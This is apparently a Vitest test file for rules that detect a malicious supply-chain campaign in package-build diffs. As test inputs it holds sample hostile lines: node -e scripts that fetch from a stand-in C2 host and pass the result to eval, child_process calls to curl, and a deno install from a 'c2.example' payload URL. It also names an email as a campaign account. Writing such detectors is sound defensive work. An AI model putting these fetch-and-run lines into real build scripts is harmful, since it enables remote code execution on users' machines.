import { describe, expect, it } from 'vitest';
import { CAMPAIGN_RULES } from './campaign.rules';
import { addedOnlyDiff, makeChange, ruleById } from './test-support';

describe('campaign rules', () => {
  it.each([
    ['NPM-001', 'npm install atomic-lockfile'],
    ['NPM-001', 'npm install -g evilpkg'],
    ['NPM-001', 'npm i -g evilpkg'],
    ['NPM-001', 'bun install js-digest'],
    ['NPM-001', 'yarn add left-pad'],
    ['NPM-001', 'npx -y evilpkg'],
    ['NPM-002', 'npm install atomic-lockfile'],
    ['NPM-002', 'bun install lockfile-js'],
    ['CAUR-NPM-CACHE', 'cp -r ~/.npm/_cacache /tmp/cache'],
  ])('flags %s for %j', (id, line) => {
    expect(ruleById(CAMPAIGN_RULES, id).check(makeChange(addedOnlyDiff([line])))).not.toBeNull();
  });

  it('scopes package manager installs to PKGBUILD and install scriptlets', () => {
    const pkgbuild = makeChange(addedOnlyDiff(['npm install atomic-lockfile']), { new_path: 'foo/PKGBUILD' });
    const install = makeChange(addedOnlyDiff(['npm install atomic-lockfile']), { new_path: 'foo/foo.install' });
    const script = makeChange(addedOnlyDiff(['npm install atomic-lockfile']), { new_path: 'foo/build.sh' });

    expect(ruleById(CAMPAIGN_RULES, 'NPM-001').check(pkgbuild)).not.toBeNull();
    expect(ruleById(CAMPAIGN_RULES, 'NPM-001').check(install)).not.toBeNull();
    expect(ruleById(CAMPAIGN_RULES, 'NPM-001').check(script)).toBeNull();

    for (const id of ['CAUR-NODE-EVAL', 'CAUR-NODE-CHILD-PROCESS', 'CAUR-DENO-FETCH']) {
      expect(ruleById(CAMPAIGN_RULES, id).check(script)).toBeNull();
      expect(ruleById(CAMPAIGN_RULES, id).check(pkgbuild)).toBeNull();
    }
  });

  it.each([
    ['CAUR-NODE-EVAL', "node -e \"require('http').get('http://c2.example')\""],
    ['CAUR-NODE-EVAL', 'node --eval payload.js'],
    ['CAUR-NODE-CHILD-PROCESS', 'node -e "require(\'child_process\').execSync(curl)"'],
    ['CAUR-NODE-CHILD-PROCESS', 'const { execSync } = require("child_process");'],
    ['CAUR-DENO-FETCH', 'deno install -n x https://c2.example/payload.ts'],
  ])('flags %s for %j', (id, line) => {
    expect(ruleById(CAMPAIGN_RULES, id).check(makeChange(addedOnlyDiff([line])))).not.toBeNull();
  });

  describe('CAUR-NODE-EVAL severity', () => {
    const rule = ruleById(CAMPAIGN_RULES, 'CAUR-NODE-EVAL');

    it('reports a multi-line package.json edit as a warning', () => {
      const change = makeChange(
        addedOnlyDiff([
          'build() {',
          '  node -e "',
          "    const fs = require('fs');",
          "    let pkg = JSON.parse(fs.readFileSync('package.json', 'utf8'));",
          "    fs.writeFileSync('package.json', JSON.stringify(pkg, null, 2) + '\\n');",
          '  "',
          '}',
        ]),
      );

      expect(rule.check(change)).toMatchObject({ line: 2, severity: 'warning' });
    });

    it.each([
      ['a network module on a later line', ['node -e "', "  require('https').get('https://c2.example')", '"']],
      ['fetch in a single-quoted script', ['node -e \'fetch("https://c2.example").then(r => r.text()).then(eval)\'']],
      ['a script that is only a variable', ['node -e "$payload"']],
      ['a script that is only a substitution', ['node -e "$(cat stage.js)"']],
      ['a script file argument', ['node --eval payload.js']],
    ])('keeps critical for %s', (label, lines) => {
      const hit = rule.check(makeChange(addedOnlyDiff(lines)));

      expect(hit).not.toBeNull();
      expect(hit?.severity).toBeUndefined();
    });
  });

  it('does not flag unrelated npm usage', () => {
    const change = makeChange(addedOnlyDiff(['npm run build', 'npm ci', 'npm install --omit=dev', 'npm install \\']));
    expect(ruleById(CAMPAIGN_RULES, 'NPM-001').check(change)).toBeNull();
  });

  it('keeps direct global or unpinned fetches critical', () => {
    expect(
      ruleById(CAMPAIGN_RULES, 'NPM-001').check(makeChange(addedOnlyDiff(['npm install -g evilpkg']))),
    ).not.toBeNull();
    const unpinned = ruleById(CAMPAIGN_RULES, 'NPM-001').check(
      makeChange(addedOnlyDiff(['npm install --no-package-lock --prefix . etcher-sdk ws lodash'])),
    );
    expect(unpinned?.severity).toBeUndefined();
  });

  it('downgrades lockfile-pinned and build-staging invocations to warnings', () => {
    expect(ruleById(CAMPAIGN_RULES, 'NPM-001-INFO').informational).toBe(true);
    const frozen = ruleById(CAMPAIGN_RULES, 'NPM-001-INFO').check(
      makeChange(addedOnlyDiff(['yarn install --frozen-lockfile --network-timeout 120000'])),
    );
    expect(frozen).not.toBeNull();

    const staging = ruleById(CAMPAIGN_RULES, 'NPM-001-INFO').check(
      makeChange(addedOnlyDiff(['npm install -g --prefix "$pkgdir/usr" $_npmname@$pkgver'])),
    );
    expect(staging).not.toBeNull();

    const srcdir = ruleById(CAMPAIGN_RULES, 'NPM-001-INFO').check(
      makeChange(addedOnlyDiff(['npm install --cache "${srcdir}/npm-cache" --include dev'])),
    );
    expect(srcdir).not.toBeNull();
    // Staging/pinned must not be flagged as critical NPM-001.
    expect(
      ruleById(CAMPAIGN_RULES, 'NPM-001').check(makeChange(addedOnlyDiff(['npm install -g --prefix "$pkgdir/usr" x']))),
    ).toBeNull();
  });

  it('flags swapped maintainer emails but not legitimate promotions', () => {
    const swap = makeChange(
      [
        '@@ -1,3 +1,3 @@',
        '-# Maintainer: Jane <jane@old.example>',
        '+# Maintainer: Jane <jane@new.example>',
        ' pkgname=x',
      ].join('\n'),
      { new_path: 'foo/PKGBUILD' },
    );
    expect(ruleById(CAMPAIGN_RULES, 'CAUR-IDENTITY-SWAP').check(swap)).not.toBeNull();

    const promotion = makeChange(
      [
        '@@ -1,3 +1,4 @@',
        ' # Maintainer: Jane <jane@example.org>',
        '+# Contributor: Jane <jane@example.org>',
        ' pkgname=x',
      ].join('\n'),
      { new_path: 'foo/PKGBUILD' },
    );
    expect(ruleById(CAMPAIGN_RULES, 'CAUR-IDENTITY-SWAP').check(promotion)).toBeNull();
  });

  it('flags known campaign account emails in PKGBUILDs', () => {
    const change = makeChange(addedOnlyDiff(['# Maintainer: Jane <krisztinavarga@gmail.com>']), {
      new_path: 'foo/PKGBUILD',
    });
    expect(ruleById(CAMPAIGN_RULES, 'CAUR-CAMPAIGN-ACCOUNT').check(change)).not.toBeNull();
  });
});
